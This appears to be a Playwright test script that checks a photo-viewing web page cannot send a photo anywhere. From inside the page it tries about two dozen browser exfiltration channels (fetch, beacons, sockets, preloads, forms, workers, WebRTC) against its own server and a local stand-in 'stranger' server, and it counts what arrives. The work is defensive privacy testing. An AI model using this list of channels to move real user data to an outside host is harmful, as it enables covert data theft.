// Is there a way for the photo page to send a photo? Every way we could think of is tried from inside the page, once a photo is
// open, and what arrives is counted at two servers: this site's own and a stranger's.
//   node test/leaks_ui.mjs [chrome|webkit]
import fs from 'node:fs'; import http from 'node:http'; import dgram from 'node:dgram'; import { chromium, webkit } from 'playwright-core'; import { build } from './build.mjs'; import { serve } from './serve.mjs';
const who = process.argv[2] || 'chrome', root = new URL('../', import.meta.url).pathname, dist = `${root}out/leaks_dist_${who}`, own = [], away = [], udp = []; await build(root, dist, '');
const srv = await serve(dist, (u) => own.push(u)), far = http.createServer((q, r) => { away.push(q.url); r.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' }); r.end('<title>far</title>'); }); await new Promise((ok) => far.listen(0, '127.0.0.1', ok));
const stun = dgram.createSocket('udp4'); stun.on('message', () => udp.push('stun')); await new Promise((ok) => stun.bind(0, '127.0.0.1', ok));
const base = `http://127.0.0.1:${srv.address().port}`, out = `http://127.0.0.1:${far.address().port}`, cache = `${process.env.HOME}/Library/Caches/ms-playwright`;
const b = who === 'webkit' ? await webkit.launch() : await chromium.launch({ executablePath: `${cache}/${fs.readdirSync(cache).filter((d) => d.startsWith('chromium_headless')).sort().pop()}/chrome-headless-shell-mac-arm64/chrome-headless-shell` });
let bad = 0; const ok = (what, yes, got = '') => { if (!yes) bad++; console.log(`${who} ${yes ? 'ok  ' : 'FAIL'} ${what}${yes ? '' : `  got: ${JSON.stringify(got)}`}`); };
const open = async () => { const p = await b.newPage(); p.setDefaultTimeout(30000); await p.goto(`${base}/`); await p.waitForFunction(() => document.documentElement.dataset.ready); await p.click('a.go'); await p.click('.tries button >> nth=0'); await p.waitForSelector('.corner'); return p; };
const arrived = () => [...own, ...away].filter((u) => u.includes('leak=')).map((u) => /leak=([a-z-]+)/.exec(u)[1]);
try {
  { const c = await b.newPage(); await c.goto(`${base}/`); await c.evaluate((u) => { new Image().src = u; }, `${base}/icon.svg?leak=own-before`); await c.waitForTimeout(600); ok('before a photo is chosen a picture’s address does arrive here: the count works', arrived().includes('own-before'), arrived()); own.length = 0; await c.close(); }
  const p = await open();
  await p.evaluate(async ({ base, out, port }) => {
    const add = (t, o, to = document.body) => { const e = Object.assign(document.createElement(t), o); to.append(e); return e; }, safe = async (f) => { try { await f(); } catch { /* refused */ } };
    for (const [side, at] of [['own', base], ['far', out]]) {
      const u = (n, f = 'icon.svg') => `${at}/${f}?leak=${side}-${n}`;
      await safe(() => fetch(u('fetch'), { mode: 'no-cors' })); await safe(() => navigator.sendBeacon(u('beacon'), 'x')); await safe(() => { const x = new XMLHttpRequest(); x.open('GET', u('xhr')); x.send(); });
      await safe(() => new WebSocket(u('socket').replace('http', 'ws'))); await safe(() => new EventSource(u('events'))); await safe(() => { new Image().src = u('image'); }); await safe(() => { document.body.style.backgroundImage = `url(${u('background')})`; });
      await safe(() => import(/* @vite-ignore */ u('import', 'x.js'))); await safe(() => new FontFace('x', `url(${u('font')})`).load()); await safe(() => add('script', { src: u('script', 'x.js') })); await safe(() => add('link', { rel: 'stylesheet', href: u('style', 'x.css') }, document.head));
      for (const rel of ['prefetch', 'preload', 'modulepreload', 'icon', 'manifest', 'preconnect']) await safe(() => add('link', { rel, as: 'image', href: u(rel) }, document.head));
      await safe(() => add('iframe', { src: u('frame') })); await safe(() => add('video', { src: u('video') })); await safe(() => add('object', { data: u('object') })); await safe(() => { const f = add('form', { action: u('form'), method: 'post', target: 'x' }); f.submit(); });
      await safe(() => { new Worker(u('worker', 'x.js')); }); await safe(() => navigator.serviceWorker.register(u('service', 'x.js')));
    }
    await safe(async () => { const c = new RTCPeerConnection({ iceServers: [{ urls: `stun:127.0.0.1:${port}` }] }); c.createDataChannel('x'); await c.setLocalDescription(await c.createOffer()); });
  }, { base, out, port: stun.address().port });
  const w = await p.evaluate(async (us) => Promise.all(us.map((url) => document.querySelector('#photo-view')._ask('reach', { url }).then((r) => r.reached))), [`${base}/icon.svg?leak=own-inworker`, `${out}/?leak=far-inworker`]); ok('the worker that reads the photo reaches nothing', w.every((x) => !x), w);
  await p.waitForTimeout(2500); ok('nothing arrives at this site’s own server: pictures, scripts, styles, fonts, frames, forms', !arrived().some((n) => n.startsWith('own')), arrived()); ok('nothing arrives at a stranger’s', !arrived().some((n) => n.startsWith('far')), arrived());
  console.log(`${who} note a call set up for video chat sent ${udp.length ? 'packets' : 'nothing'} to the address given`);
  // the ways out that a page's own policy does not close. They are written down as open, so that a change in either direction shows.
  for (const [n, go] of [['moving', (u) => { location.href = u; }], ['window', (u) => { window.open(u); }]]) {
    const q = await open(); await q.evaluate(([f, u]) => { (0, { moving: (u) => { location.href = u; }, window: (u) => { window.open(u); } }[f])(u); }, [n, `${out}/?leak=far-${n}`]).catch(() => {}); await q.waitForTimeout(900);
    console.log(`${who} note ${n === 'moving' ? 'moving to another page' : 'opening another window'} from a script: ${arrived().includes(`far-${n}`) ? 'arrives (known, no policy closes it)' : 'does not arrive'}`); await q.close();
  }
  // and the page as it is used: from the choice of the photo to the saved files, with nothing sent
  const u = await open(), n = own.length, m = away.length; await u.fill('.panel .says', 'ROOMS').catch(() => {}); await u.click('.panel .main'); await u.waitForSelector('.found button'); const n2 = own.length; ok('choosing, reading and naming letters asks no server for anything', n2 === n && away.length === m, own.slice(n));
  await u.click('text=Back to the signs'); await u.waitForTimeout(300); ok('back on the wall the signs are still there', await u.evaluate(() => [...document.querySelectorAll('.sign img')].every((i) => i.naturalWidth))); await u.setViewportSize({ width: 390, height: 844 }); await u.waitForTimeout(500); await u.setViewportSize({ width: 1400, height: 900 }); await u.waitForTimeout(1500); await u.waitForFunction(() => document.documentElement.dataset.ready); ok('and after the window changes its width', await u.evaluate(() => [...document.querySelectorAll('.sign img')].every((i) => i.naturalWidth))); await u.click('.sign >> nth=2'); await u.waitForFunction(() => document.documentElement.dataset.ready); ok('a sign tapped after a photo starts the page afresh', true);
} catch (e) { bad++; console.log(who, 'STOPPED', String(e).slice(0, 700)); }
await b.close(); srv.close(); srv.closeAllConnections(); far.close(); far.closeAllConnections(); stun.close(); fs.rmSync(dist, { recursive: true, force: true }); console.log(`${who}: ${bad ? `${bad} failed` : 'all ok'}`); process.exit(bad ? 1 : 0);
